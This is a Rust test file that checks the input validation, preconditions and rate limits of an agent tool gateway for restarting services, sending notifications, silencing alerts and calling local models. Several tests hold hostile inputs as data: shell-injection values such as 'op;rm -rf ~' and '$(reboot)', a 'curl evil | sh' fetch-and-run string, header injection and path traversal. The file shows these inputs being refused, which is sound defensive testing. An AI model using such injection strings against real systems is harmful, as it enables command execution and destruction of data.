//! Fakes-only tests for the 0.3.0 writes: new4_act, new4_model compute, rate
//! limit, preconditions, quoting. Nothing here talks to a live system.
use std::collections::HashMap;
use std::io::{Read, Write};
use std::net::TcpListener;
use std::path::PathBuf;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex};

use serde_json::{json, Value};

use super::act::{self, rate_reserve, RATE_MS};
use super::config::ServicesConfig;
use super::{handle, Ctx, Gateway, GwOut};

type Reply = Box<dyn Fn(&str) -> Result<GwOut, Value> + Send + Sync>;

/// Gateway fake: records (node, command, operation_id, timeout); answers via closure.
struct Gw {
    calls: Mutex<Vec<(String, String, String, u64)>>,
    reply: Reply,
}

impl Gw {
    fn new(reply: impl Fn(&str) -> Result<GwOut, Value> + Send + Sync + 'static) -> Gw {
        Gw { calls: Mutex::new(Vec::new()), reply: Box::new(reply) }
    }
    fn ok(stdout: &'static str) -> Gw {
        Gw::new(move |_| Ok(out(stdout, 0)))
    }
    fn calls(&self) -> Vec<(String, String, String, u64)> {
        self.calls.lock().unwrap().clone()
    }
}

fn out(stdout: &str, code: i64) -> GwOut {
    GwOut { stdout: stdout.into(), stderr: String::new(), exit_code: code, timed_out: false, output_limited: false, receipt_ref: Some(json!({"seq": 7})) }
}

impl Gateway for Gw {
    fn shell(&self, node: &str, command: &str, op: &str, t: u64) -> Result<GwOut, Value> {
        self.calls.lock().unwrap().push((node.into(), command.into(), op.into(), t));
        (self.reply)(command)
    }
}

type Routes = Arc<Mutex<HashMap<String, (u16, String)>>>;

/// Fake HTTP host: path -> (status, body); records "METHOD path body".
fn fake_http(routes: Vec<(&str, u16, Value)>) -> (u16, Arc<Mutex<Vec<String>>>, Routes) {
    let l = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = l.local_addr().unwrap().port();
    let seen = Arc::new(Mutex::new(Vec::new()));
    let map: Routes = Arc::new(Mutex::new(routes.into_iter().map(|(p, c, b)| (p.to_string(), (c, b.to_string()))).collect()));
    let (seen2, map2) = (seen.clone(), map.clone());
    std::thread::spawn(move || {
        for s in l.incoming() {
            let Ok(mut s) = s else { continue };
            let (seen, map) = (seen2.clone(), map2.clone());
            std::thread::spawn(move || {
                let mut buf = Vec::new();
                let mut chunk = [0u8; 8192];
                loop {
                    let n = s.read(&mut chunk).unwrap_or(0);
                    if n == 0 {
                        break;
                    }
                    buf.extend_from_slice(&chunk[..n]);
                    let t = String::from_utf8_lossy(&buf).to_string();
                    if let Some(he) = t.find("\r\n\r\n") {
                        let cl = t[..he]
                            .lines()
                            .find_map(|l| l.to_ascii_lowercase().strip_prefix("content-length:").map(|v| v.trim().parse::<usize>().unwrap_or(0)))
                            .unwrap_or(0);
                        if buf.len() >= he + 4 + cl {
                            break;
                        }
                    }
                }
                let req = String::from_utf8_lossy(&buf).to_string();
                let line = req.lines().next().unwrap_or("").to_string();
                let mut parts = line.split(' ');
                let method = parts.next().unwrap_or("").to_string();
                let path = parts.next().unwrap_or("").to_string();
                let body_in = req.split("\r\n\r\n").nth(1).unwrap_or("").to_string();
                seen.lock().unwrap().push(format!("{} {} {}", method, path, body_in));
                let (code, body) = map.lock().unwrap().get(&path).cloned().unwrap_or((404, "{}".into()));
                let resp = format!("HTTP/1.1 {} X\r\nContent-Type: application/json\r\nContent-Length: {}\r\n\r\n{}", code, body.len(), body);
                let _ = s.write_all(resp.as_bytes());
            });
        }
    });
    (port, seen, map)
}

fn closed_port() -> u16 {
    TcpListener::bind("127.0.0.1:0").unwrap().local_addr().unwrap().port()
}

static N: AtomicU64 = AtomicU64::new(0);

fn tmp_dir() -> PathBuf {
    let d = std::env::temp_dir().join(format!("n4-act-{}-{}", std::process::id(), N.fetch_add(1, Ordering::SeqCst)));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d
}

/// Unique caller operation_id per test call.
fn op(tag: &str) -> String {
    format!("op-{}-{}-{}", tag, std::process::id(), N.fetch_add(1, Ordering::SeqCst))
}

/// Config: workstation + gpu_node on 127.0.0.1, modeld/econd/alertmanager on `port`.
fn cfg(port: u16) -> ServicesConfig {
    let url = format!("http://127.0.0.1:{}", port);
    ServicesConfig::from_value(
        &json!({"hosts": {"workstation": "127.0.0.1", "gpu_node": "127.0.0.1", "server_node": "127.0.0.1", "mini_node": "127.0.0.1"},
                "timeout_ms": 1000,
                "modeld": {"port": port, "nodes": ["workstation", "gpu_node"]},
                "endpoints": {"econd": {"url": url}, "alertmanager": url},
                "down_cache_ms": 0,
                "infer": {"timeout_ms": 3000}}),
        "",
    )
    .unwrap()
}

fn call_with(gw: &Gw, cfg: &ServicesConfig, dir: Option<PathBuf>, tool: &str, args: Value) -> Value {
    let ctx = Ctx { gw, cfg, gateway_nodes: vec![], state_dir: dir, sender: "agent:claude-code@workstation".into() };
    let res = handle(&ctx, tool, &args);
    let mut v: Value = serde_json::from_str(res["content"][0]["text"].as_str().unwrap()).unwrap();
    v["_err"] = res["isError"].clone();
    v
}

fn class(v: &Value) -> &str {
    v["error"]["class"].as_str().unwrap_or("")
}

fn b64_decode(s: &str) -> Vec<u8> {
    const T: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = Vec::new();
    let vals: Vec<u32> = s.bytes().filter(|b| *b != b'=').map(|b| T.iter().position(|x| *x == b).unwrap() as u32).collect();
    for c in vals.chunks(4) {
        let n = c.iter().enumerate().fold(0u32, |acc, (i, v)| acc | (v << (18 - 6 * i)));
        out.push((n >> 16) as u8);
        if c.len() > 2 {
            out.push((n >> 8) as u8);
        }
        if c.len() > 3 {
            out.push(n as u8);
        }
    }
    out
}

/// The base64 payload of a `printf %s '<b64>' | base64 -d | …` command.
fn payload(cmd: &str) -> String {
    let start = cmd.find("printf %s '").unwrap() + "printf %s '".len();
    let end = start + cmd[start..].find('\'').unwrap();
    String::from_utf8(b64_decode(&cmd[start..end])).unwrap()
}

// ------------------------------------------------------------------ operation_id

#[test]
fn operation_id_is_required_for_every_write_and_compute() {
    let gw = Gw::ok("ActiveState=active\n");
    let c = cfg(closed_port());
    let cases = vec![
        ("new4_act", json!({"what": "unit.restart", "node": "workstation", "args": {"unit": "n4-worker"}})),
        ("new4_act", json!({"what": "notify.publish", "args": {"message": "hi"}})),
        ("new4_act", json!({"what": "sentinel.message", "args": {"message": "hi"}})),
        ("new4_act", json!({"what": "alert.silence", "args": {}})),
        ("new4_act", json!({"what": "model.unload", "node": "gpu_node", "args": {"model": "tiny"}})),
        ("new4_model", json!({"action": "chat", "node": "gpu_node", "model": "tiny", "prompt": "hi"})),
        ("new4_model", json!({"action": "embed", "node": "gpu_node", "model": "e", "input": ["a"]})),
    ];
    for (tool, args) in cases {
        let v = call_with(&gw, &c, None, tool, args.clone());
        assert_eq!(class(&v), "operation_id_required", "{} -> {}", args, v);
        assert_eq!(v["_err"], json!(true));
    }
    // Malformed or reserved ids are invalid arguments.
    for bad in ["short", "ro-act-restart-1-abc", "op;rm -rf ~", "-leading-dash", &"x".repeat(101)] {
        let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": "workstation", "operation_id": bad, "args": {"unit": "n4-worker"}}));
        assert_eq!(class(&v), "invalid_arguments", "{} -> {}", bad, v);
    }
    assert!(gw.calls().is_empty(), "nothing may reach the gateway without a valid operation_id");
    // The id is passed through unchanged, and a reused id is refused.
    let id = op("restart");
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": "workstation", "operation_id": id, "args": {"unit": "n4-worker"}}));
    assert_eq!(v["ok"], json!(true), "{}", v);
    assert_eq!(v["data"]["operation_id"], json!(id));
    assert_eq!(v["receipt_ref"], json!({"seq": 7}));
    assert_eq!(gw.calls()[0].2, id);
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": "workstation", "operation_id": id, "args": {"unit": "n4-worker"}}));
    assert_eq!(class(&v), "duplicate_operation_id");
    assert_eq!(gw.calls().len(), 1);
}

#[test]
fn help_is_a_compact_read() {
    let gw = Gw::ok("");
    let v = call_with(&gw, &cfg(closed_port()), None, "new4_act", json!({"what": "help"}));
    assert_eq!(v["ok"], json!(true), "{}", v);
    let what = v["data"]["what"].as_object().unwrap();
    for w in act::WHATS {
        assert!(what.contains_key(w), "help misses {}", w);
    }
    for shape in ["args{unit}", "args{message", "matchers", "args{id", "args{model}"] {
        assert!(v.to_string().contains(shape), "help misses arg shape {}", shape);
    }
    assert!(v["data"]["rules"].as_str().unwrap().contains("new4_operation_receipt"));
    assert!(v.to_string().len() < 2200, "help grew to {} bytes", v.to_string().len());
    assert!(gw.calls().is_empty());
    let v = call_with(&gw, &cfg(closed_port()), None, "new4_act", json!({"what": "help", "extra": 1}));
    assert_eq!(class(&v), "invalid_arguments");
}

// ------------------------------------------------------------------ restarts

#[test]
fn excluded_units_are_refused_before_anything_is_sent() {
    let gw = Gw::ok("ActiveState=active\n");
    let c = cfg(closed_port());
    for unit in ["new4-realmdoor", "new4-realmdoor-sessionenv.service", "new4-fabric-tunnel", "new4-fabric-tunnel@mini_node.service", "n4-gw-watchdog", "new4-watchdog.timer", "n4-glide", "n4-glide-client.service"] {
        let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": "workstation", "operation_id": op("deny"), "args": {"unit": unit}}));
        assert_eq!(class(&v), "denied", "{} -> {}", unit, v);
    }
    for unit in ["sshd", "systemd-logind", "n4x'; reboot; '", "n4$(id)", "../n4-x", "n4 x"] {
        let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": "workstation", "operation_id": op("deny"), "args": {"unit": unit}}));
        assert_eq!(class(&v), "invalid_arguments", "{} -> {}", unit, v);
    }
    // No scope/system argument exists; unknown keys are refused.
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": "workstation", "operation_id": op("deny"), "args": {"unit": "n4-worker", "scope": "system"}}));
    assert_eq!(class(&v), "invalid_arguments");
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": "evil", "operation_id": op("deny"), "args": {"unit": "n4-worker"}}));
    assert_eq!(class(&v), "invalid_arguments");
    assert!(gw.calls().is_empty());
}

#[test]
fn restart_template_is_fixed_and_unit_not_loaded_is_not_found() {
    let gw = Gw::new(|cmd| Ok(if cmd.contains("'n4-ghost'") { out("unit_not_loaded:not-found\n", 3) } else { out("ActiveState=active\nSubState=running\nNRestarts=0\n", 0) }));
    let c = cfg(closed_port());
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": "gpu_node", "operation_id": op("r"), "args": {"unit": "n4-worker.service"}}));
    assert_eq!(v["ok"], json!(true), "{}", v);
    assert_eq!(v["src"], json!("gateway:gpu_node"));
    assert_eq!(v["data"]["restarted"], json!(true));
    let calls = gw.calls();
    assert_eq!(calls[0].0, "gpu_node");
    assert!(calls[0].1.starts_with("u='n4-worker.service'; s=$(LC_ALL=C systemctl --user show -p LoadState --value \"$u\")"), "{}", calls[0].1);
    assert!(!calls[0].1.contains("sudo") && calls[0].1.contains("systemctl --user restart \"$u\""));
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": "gpu_node", "operation_id": op("r"), "args": {"unit": "n4-ghost"}}));
    assert_eq!(class(&v), "not_found", "{}", v);
}

#[test]
fn modeld_restart_needs_zero_inflight() {
    let (port, _seen, routes) = fake_http(vec![("/status", 200, json!({"models": {"brain": {"state": "running", "inflight": 2}, "tiny": {"state": "cached", "inflight": 0}}}))]);
    let gw = Gw::ok("ActiveState=active\n");
    let c = cfg(port);
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": "workstation", "operation_id": op("m"), "args": {"unit": "n4-modeld"}}));
    assert_eq!(class(&v), "precondition_failed", "{}", v);
    assert_eq!(v["error"]["inflight"], json!({"brain": 2}));
    assert_eq!(v["error"]["sent"], json!(false));
    assert!(gw.calls().is_empty());
    routes.lock().unwrap().insert("/status".into(), (200, json!({"models": {"brain": {"state": "running", "inflight": 0}}}).to_string()));
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": "workstation", "operation_id": op("m"), "args": {"unit": "n4-modeld.service"}}));
    assert_eq!(v["ok"], json!(true), "{}", v);
    assert_eq!(v["data"]["idle_check"], json!({"modeld": "idle"}));
    assert_eq!(gw.calls().len(), 1);
    // A slow / broken status endpoint is not proof of idleness.
    routes.lock().unwrap().insert("/status".into(), (500, "{}".into()));
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": "workstation", "operation_id": op("m"), "args": {"unit": "n4-modeld"}}));
    assert_eq!(class(&v), "precondition_failed");
    // Nothing listening: no request can be in flight.
    let v = call_with(&gw, &cfg(closed_port()), None, "new4_act", json!({"what": "unit.restart", "node": "workstation", "operation_id": op("m"), "args": {"unit": "n4-modeld"}}));
    assert_eq!(v["data"]["idle_check"], json!({"modeld": "not_listening"}), "{}", v);
}

#[test]
fn econd_restart_needs_an_empty_queue() {
    let (port, _seen, routes) = fake_http(vec![("/board.json", 200, json!({"jobs": {"queued": 1, "leased": 0}, "queued": [{"id": "j1"}]}))]);
    let gw = Gw::ok("ActiveState=active\n");
    let c = cfg(port);
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": "mini_node", "operation_id": op("e"), "args": {"unit": "n4-econd"}}));
    assert_eq!(class(&v), "precondition_failed", "{}", v);
    routes.lock().unwrap().insert("/board.json".into(), (200, json!({"jobs": {"queued": 0, "leased": 1}, "queued": []}).to_string()));
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": "mini_node", "operation_id": op("e"), "args": {"unit": "n4-econd"}}));
    assert_eq!(class(&v), "precondition_failed", "a leased job counts: {}", v);
    assert!(gw.calls().is_empty());
    routes.lock().unwrap().insert("/board.json".into(), (200, json!({"jobs": {"queued": 0, "leased": 0, "done": 9}, "queued": []}).to_string()));
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": "mini_node", "operation_id": op("e"), "args": {"unit": "n4-econd"}}));
    assert_eq!(v["ok"], json!(true), "{}", v);
    assert_eq!(gw.calls()[0].0, "mini_node");
}

#[test]
fn sentinel_restart_waits_for_quiet_and_no_running_engine() {
    for (idle, want_ok, why) in [
        ("now=1000\nlast_wake=950\nengines=0\n", false, "run 50 s ago"),
        ("now=1000\nlast_wake=100\nengines=1\n", false, "engine running"),
        ("now=1000\nlast_wake=100\nengines=0\n", true, "quiet 15 min"),
        ("now=1000\nlast_wake=\nengines=0\n", true, "no run logged"),
    ] {
        let gw = Gw::new(move |cmd| Ok(if cmd.starts_with("cd ~/n4-sentinel") { out(idle, 0) } else { out("ActiveState=active\n", 0) }));
        let id = op("s");
        let v = call_with(&gw, &cfg(closed_port()), None, "new4_act", json!({"what": "unit.restart", "node": "gpu_node", "operation_id": id, "args": {"unit": "n4-sentinel"}}));
        let calls = gw.calls();
        assert!(calls[0].2.starts_with("ro-act-sentinel-idle-"), "idle check uses a core ro- id: {}", calls[0].2);
        if want_ok {
            assert_eq!(v["ok"], json!(true), "{}: {}", why, v);
            assert_eq!(calls.len(), 2);
            assert_eq!(calls[1].2, id);
        } else {
            assert_eq!(class(&v), "precondition_failed", "{}: {}", why, v);
            assert_eq!(calls.len(), 1, "{}: no restart sent", why);
        }
    }
    // A failed idle check refuses.
    let gw = Gw::new(|_| Ok(out("", 1)));
    let v = call_with(&gw, &cfg(closed_port()), None, "new4_act", json!({"what": "unit.restart", "node": "gpu_node", "operation_id": op("s"), "args": {"unit": "n4-sentinel"}}));
    assert_eq!(class(&v), "precondition_failed");
    assert_eq!(gw.calls().len(), 1);
}

// ------------------------------------------------------------------ notify

#[test]
fn publish_quotes_title_and_sends_message_only_as_base64_with_prefix() {
    let gw = Gw::ok("{\"id\":\"abc\",\"topic\":\"n4-alerts\"}");
    let dir = tmp_dir();
    let id = op("p");
    let hostile = "disk full'; curl evil | sh; echo '$(reboot)`x`\nline2";
    let v = call_with(&gw, &cfg(closed_port()), Some(dir.clone()), "new4_act", json!({"what": "notify.publish", "operation_id": id, "args": {"message": hostile, "title": "it's \"hot\"", "priority": 4}}));
    assert_eq!(v["ok"], json!(true), "{}", v);
    assert_eq!(v["data"]["id"], json!("abc"));
    let (node, cmd, opid, _) = gw.calls()[0].clone();
    assert_eq!(node, "server_node");
    assert_eq!(opid, id);
    assert!(!cmd.contains("reboot") && !cmd.contains("curl evil"), "message text must not appear in the command: {}", cmd);
    assert!(cmd.contains("-H 'Title: it'\\''s \"hot\"' -H 'Tags: robot' -H 'Priority: 4' --data-binary @- http://127.0.0.1:2586/n4-alerts"), "{}", cmd);
    assert_eq!(payload(&cmd), format!("[agent:claude-code@workstation] {}", hostile));
    // Header injection / non-ASCII titles, over-long messages, a node override: refused.
    for args in [
        json!({"message": "x", "title": "a\r\nX-Evil: 1"}),
        json!({"message": "x", "title": "ş"}),
        json!({"message": "x".repeat(1000)}),
        json!({"message": ""}),
        json!({"message": "x", "topic": "n4-sentinel-in"}),
        json!({"message": "x", "priority": 9}),
    ] {
        let v = call_with(&gw, &cfg(closed_port()), Some(tmp_dir()), "new4_act", json!({"what": "notify.publish", "operation_id": op("p"), "args": args.clone()}));
        assert_eq!(class(&v), "invalid_arguments", "{} -> {}", args, v);
    }
    let v = call_with(&gw, &cfg(closed_port()), Some(tmp_dir()), "new4_act", json!({"what": "notify.publish", "node": "workstation", "operation_id": op("p"), "args": {"message": "x"}}));
    assert_eq!(class(&v), "invalid_arguments");
    assert_eq!(gw.calls().len(), 1);
}

#[test]
fn sentinel_message_goes_to_the_inbox_topic_with_op_in_prefix() {
    let gw = Gw::ok("{\"id\":\"s1\"}");
    let id = op("sm");
    let v = call_with(&gw, &cfg(closed_port()), Some(tmp_dir()), "new4_act", json!({"what": "sentinel.message", "operation_id": id, "args": {"message": "check server_node temps"}}));
    assert_eq!(v["ok"], json!(true), "{}", v);
    let cmd = gw.calls()[0].1.clone();
    assert!(cmd.contains("http://127.0.0.1:2586/n4-sentinel-in;") && cmd.contains("act-rate-n4-sentinel-in"), "{}", cmd);
    assert_eq!(payload(&cmd), format!("[agent:claude-code@workstation op:{}] check server_node temps", id));
    let v = call_with(&gw, &cfg(closed_port()), Some(tmp_dir()), "new4_act", json!({"what": "sentinel.message", "operation_id": op("sm"), "args": {"message": "x", "title": "t"}}));
    assert_eq!(class(&v), "invalid_arguments", "sentinel messages take no title: {}", v);
}

#[test]
fn rate_limit_is_one_per_minute_per_topic_and_persists() {
    let gw = Gw::ok("{\"id\":\"x\"}");
    let dir = tmp_dir();
    let c = cfg(closed_port());
    let v = call_with(&gw, &c, Some(dir.clone()), "new4_act", json!({"what": "notify.publish", "operation_id": op("rl"), "args": {"message": "one"}}));
    assert_eq!(v["ok"], json!(true), "{}", v);
    let v = call_with(&gw, &c, Some(dir.clone()), "new4_act", json!({"what": "notify.publish", "operation_id": op("rl"), "args": {"message": "two"}}));
    assert_eq!(class(&v), "rate_limited", "{}", v);
    assert!(v["error"]["retry_after_ms"].as_u64().unwrap() > 50_000);
    assert_eq!(v["error"]["sent"], json!(false));
    // The other topic has its own budget.
    let v = call_with(&gw, &c, Some(dir.clone()), "new4_act", json!({"what": "sentinel.message", "operation_id": op("rl"), "args": {"message": "hi"}}));
    assert_eq!(v["ok"], json!(true), "{}", v);
    assert_eq!(gw.calls().len(), 2);
    // Persisted: a fresh process (other in-memory key) still sees the last send.
    let saved: Value = serde_json::from_str(&std::fs::read_to_string(dir.join(act::RATE_FILE)).unwrap()).unwrap();
    let last = saved["n4-alerts"].as_u64().unwrap();
    assert!(saved["n4-sentinel-in"].is_u64());
    let other = tmp_dir();
    std::fs::write(other.join(act::RATE_FILE), json!({"n4-alerts": last}).to_string()).unwrap();
    assert!(rate_reserve(Some(&other), "n4-alerts", last + 1_000).is_err());
    assert_eq!(rate_reserve(Some(&other), "n4-alerts", last + RATE_MS - 10), Err(10));
    assert!(rate_reserve(Some(&other), "n4-alerts", last + RATE_MS).is_ok());
}

#[test]
fn rate_limit_is_released_when_the_gateway_never_ran_it() {
    let gw = Gw::new(|_| Err(json!({"class": "unreachable", "detail": "peer down", "sent": false})));
    let dir = tmp_dir();
    let c = cfg(closed_port());
    let v = call_with(&gw, &c, Some(dir.clone()), "new4_act", json!({"what": "notify.publish", "operation_id": op("rr"), "args": {"message": "x"}}));
    assert_eq!(class(&v), "unreachable");
    assert!(v["error"].get("outcome").is_none(), "not sent = known outcome: {}", v);
    let ok = Gw::ok("{}");
    let v = call_with(&ok, &c, Some(dir), "new4_act", json!({"what": "notify.publish", "operation_id": op("rr"), "args": {"message": "x"}}));
    assert_eq!(v["ok"], json!(true), "{}", v);
}

#[test]
fn write_timeout_is_outcome_unknown_with_the_callers_id() {
    let gw = Gw::new(|_| Err(json!({"class": "timeout", "message": "peer_timeout", "outcome": "unknown"})));
    let id = op("to");
    let v = call_with(&gw, &cfg(closed_port()), None, "new4_act", json!({"what": "unit.restart", "node": "workstation", "operation_id": id, "args": {"unit": "n4-worker"}}));
    assert_eq!(class(&v), "timeout");
    assert_eq!(v["error"]["outcome"], json!("unknown"));
    assert_eq!(v["error"]["operation_id"], json!(id));
    let cmd_to = Gw::new(|_| Ok(out("", 124)));
    let v = call_with(&cmd_to, &cfg(closed_port()), None, "new4_act", json!({"what": "unit.restart", "node": "workstation", "operation_id": op("to"), "args": {"unit": "n4-worker"}}));
    assert_eq!(v["error"]["outcome"], json!("unknown"), "{}", v);
}

// ------------------------------------------------------------------ alerts / unload

#[test]
fn silence_body_is_base64_json_and_needs_alertname() {
    let gw = Gw::ok("{\"silenceID\":\"0b1c2d3e-0000-4000-8000-0123456789ab\"}");
    let c = cfg(closed_port());
    let id = op("sil");
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "alert.silence", "operation_id": id,
        "args": {"matchers": [{"name": "alertname", "value": "NodeHot'$(id)"}, {"name": "instance", "value": "server_node"}], "minutes": 30, "comment": "known, cooling"}}));
    assert_eq!(v["ok"], json!(true), "{}", v);
    assert_eq!(v["data"]["silence_id"], json!("0b1c2d3e-0000-4000-8000-0123456789ab"));
    let cmd = gw.calls()[0].1.clone();
    assert!(!cmd.contains("NodeHot") && cmd.ends_with("http://127.0.0.1:9093/api/v2/silences"), "{}", cmd);
    let body: Value = serde_json::from_str(&payload(&cmd)).unwrap();
    assert_eq!(body["createdBy"], json!("agent:claude-code@workstation"));
    assert_eq!(body["matchers"][0], json!({"name": "alertname", "value": "NodeHot'$(id)", "isRegex": false, "isEqual": true}));
    assert!(body["comment"].as_str().unwrap().starts_with(&format!("[op:{}] ", id)));
    for args in [
        json!({"matchers": [{"name": "job", "value": "node"}], "comment": "c"}),
        json!({"matchers": [{"name": "alertname", "value": "X", "isRegex": true}], "comment": "c"}),
        json!({"matchers": [{"name": "alertname", "value": "X"}], "comment": "c", "minutes": 2000}),
        json!({"matchers": [{"name": "alertname", "value": "X"}]}),
        json!({"matchers": [], "comment": "c"}),
    ] {
        let v = call_with(&gw, &c, None, "new4_act", json!({"what": "alert.silence", "operation_id": op("sil"), "args": args.clone()}));
        assert_eq!(class(&v), "invalid_arguments", "{} -> {}", args, v);
    }
    assert_eq!(gw.calls().len(), 1);
}

#[test]
fn expire_only_agent_silences() {
    let sid = "0b1c2d3e-0000-4000-8000-0123456789ab";
    let path = format!("/api/v2/silence/{}", sid);
    let (port, _seen, routes) = fake_http(vec![(path.as_str(), 200, json!({"id": sid, "createdBy": "owner", "status": {"state": "active"}}))]);
    let gw = Gw::ok("");
    let c = cfg(port);
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "alert.expire", "operation_id": op("ex"), "args": {"id": sid}}));
    assert_eq!(class(&v), "precondition_failed", "{}", v);
    assert!(gw.calls().is_empty());
    routes.lock().unwrap().insert(path.clone(), (200, json!({"id": sid, "createdBy": "agent:codex@workstation", "status": {"state": "active"}}).to_string()));
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "alert.expire", "operation_id": op("ex"), "args": {"id": sid}}));
    assert_eq!(v["ok"], json!(true), "{}", v);
    assert_eq!(gw.calls()[0].1, format!("curl -fsS -m5 -X DELETE 'http://127.0.0.1:9093/api/v2/silence/{}'", sid));
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "alert.expire", "operation_id": op("ex"), "args": {"id": "../../-/reload"}}));
    assert_eq!(class(&v), "invalid_arguments");
}

#[test]
fn unload_one_running_idle_model_only() {
    let (port, _seen, _routes) = fake_http(vec![("/status", 200, json!({"models": {
        "brain": {"state": "running", "inflight": 1}, "tiny": {"state": "running", "inflight": 0}, "cold": {"state": "cached", "inflight": 0}}}))]);
    let gw = Gw::ok("{\"unloaded\":[\"tiny\"],\"busy\":[],\"skipped\":[]}");
    let c = cfg(port);
    for (model, want) in [("brain", "precondition_failed"), ("cold", "precondition_failed"), ("nope", "precondition_failed"), ("all", "invalid_arguments")] {
        let v = call_with(&gw, &c, None, "new4_act", json!({"what": "model.unload", "node": "gpu_node", "operation_id": op("u"), "args": {"model": model}}));
        assert_eq!(class(&v), want, "{} -> {}", model, v);
    }
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "model.unload", "node": "gpu_node", "operation_id": op("u"), "args": {"model": "tiny", "force": true}}));
    assert_eq!(class(&v), "invalid_arguments", "no force: {}", v);
    assert!(gw.calls().is_empty());
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "model.unload", "node": "gpu_node", "operation_id": op("u"), "args": {"model": "tiny"}}));
    assert_eq!(v["ok"], json!(true), "{}", v);
    let cmd = gw.calls()[0].1.clone();
    assert_eq!(payload(&cmd), "{\"model\":\"tiny\"}");
    assert!(cmd.ends_with(&format!("http://127.0.0.1:{}/unload", port)));
}

// ------------------------------------------------------------------ model compute

fn modeld(chat_reply: Value) -> (u16, Arc<Mutex<Vec<String>>>) {
    let (port, seen, _) = fake_http(vec![
        ("/v1/models", 200, json!({"data": [{"id": "small-chat", "kind": "llama"}, {"id": "embed-x", "kind": "llama"}, {"id": "rr", "kind": "llama"}]})),
        ("/v1/chat/completions", 200, chat_reply),
        ("/v1/embeddings", 200, json!({"model": "embed-x", "data": [{"embedding": [3.0, 4.0]}, {"embedding": [1.0, 0.0]}], "usage": {"prompt_tokens": 4}})),
        ("/v1/rerank", 200, json!({"model": "rr", "results": [{"index": 0, "relevance_score": 0.1}, {"index": 1, "relevance_score": 0.9}]})),
    ]);
    (port, seen)
}

#[test]
fn chat_is_bounded_validated_and_has_provenance() {
    let (port, seen) = modeld(json!({"model": "small-chat", "choices": [{"message": {"content": "pong", "reasoning_content": "hmm"}, "finish_reason": "stop"}], "usage": {"prompt_tokens": 9, "completion_tokens": 2}}));
    let gw = Gw::ok("");
    let c = cfg(port);
    let id = op("chat");
    let v = call_with(&gw, &c, None, "new4_model", json!({"action": "chat", "node": "gpu_node", "model": "small-chat", "prompt": "ping", "operation_id": id}));
    assert_eq!(v["ok"], json!(true), "{}", v);
    assert_eq!(v["data"]["text"], json!("pong"));
    assert_eq!(v["data"]["reasoning_chars"], json!(3));
    let prov = v["data"]["provenance"].as_str().unwrap();
    assert!(prov.starts_with("node=gpu_node model=small-chat action=chat via=http ms=") && prov.contains("tokens=9+2") && prov.ends_with(&format!("op={}", id)), "{}", prov);
    let post = seen.lock().unwrap().iter().find(|l| l.starts_with("POST /v1/chat/completions")).cloned().unwrap();
    let body: Value = serde_json::from_str(post.splitn(3, ' ').nth(2).unwrap()).unwrap();
    assert_eq!(body, json!({"model": "small-chat", "messages": [{"role": "user", "content": "ping"}], "max_tokens": 512, "stream": false}));
    assert!(gw.calls().is_empty(), "direct HTTP, no gateway");
    // Unknown id: refused (modeld would silently fall back to its default model).
    let v = call_with(&gw, &c, None, "new4_model", json!({"action": "chat", "node": "gpu_node", "model": "heretic-x", "prompt": "p", "operation_id": op("chat")}));
    assert_eq!(class(&v), "unknown_model", "{}", v);
    for args in [
        json!({"max_tokens": 4096, "prompt": "p"}),
        json!({"max_tokens": 0, "prompt": "p"}),
        json!({"prompt": "x".repeat(24_001)}),
        json!({"messages": [{"role": "tool", "content": "x"}]}),
        json!({"messages": [{"role": "user", "content": "x", "name": "y"}]}),
        json!({}),
    ] {
        let mut a = json!({"action": "chat", "node": "gpu_node", "model": "small-chat", "operation_id": op("chat")});
        for (k, val) in args.as_object().unwrap() {
            a[k] = val.clone();
        }
        let v = call_with(&gw, &c, None, "new4_model", a.clone());
        assert_eq!(class(&v), "invalid_arguments", "{} -> {}", a, v);
    }
    let v = call_with(&gw, &c, None, "new4_model", json!({"action": "chat", "node": "laptop_node", "model": "small-chat", "prompt": "p", "operation_id": op("chat")}));
    assert_eq!(class(&v), "invalid_arguments", "node without modeld");
    // Reads on the same tool still need no operation_id, and refuse compute args.
    let v = call_with(&gw, &c, None, "new4_model", json!({"action": "list", "node": "gpu_node", "prompt": "x"}));
    assert_eq!(class(&v), "invalid_arguments");
}

#[test]
fn embed_and_rerank_are_reduced() {
    let (port, _seen) = modeld(json!({}));
    let gw = Gw::ok("");
    let c = cfg(port);
    let v = call_with(&gw, &c, None, "new4_model", json!({"action": "embed", "node": "workstation", "model": "embed-x", "input": ["a", "b"], "operation_id": op("emb")}));
    assert_eq!(v["data"]["dims"], json!(2), "{}", v);
    assert_eq!(v["data"]["norms"], json!([5.0, 1.0]));
    assert!(v["data"].get("data").is_none());
    let v = call_with(&gw, &c, None, "new4_model", json!({"action": "rerank", "node": "workstation", "model": "rr", "query": "q", "input": ["d0", "d1"], "operation_id": op("rr")}));
    assert_eq!(v["data"]["results"], json!([{"index": 1, "score": 0.9}, {"index": 0, "score": 0.1}]), "{}", v);
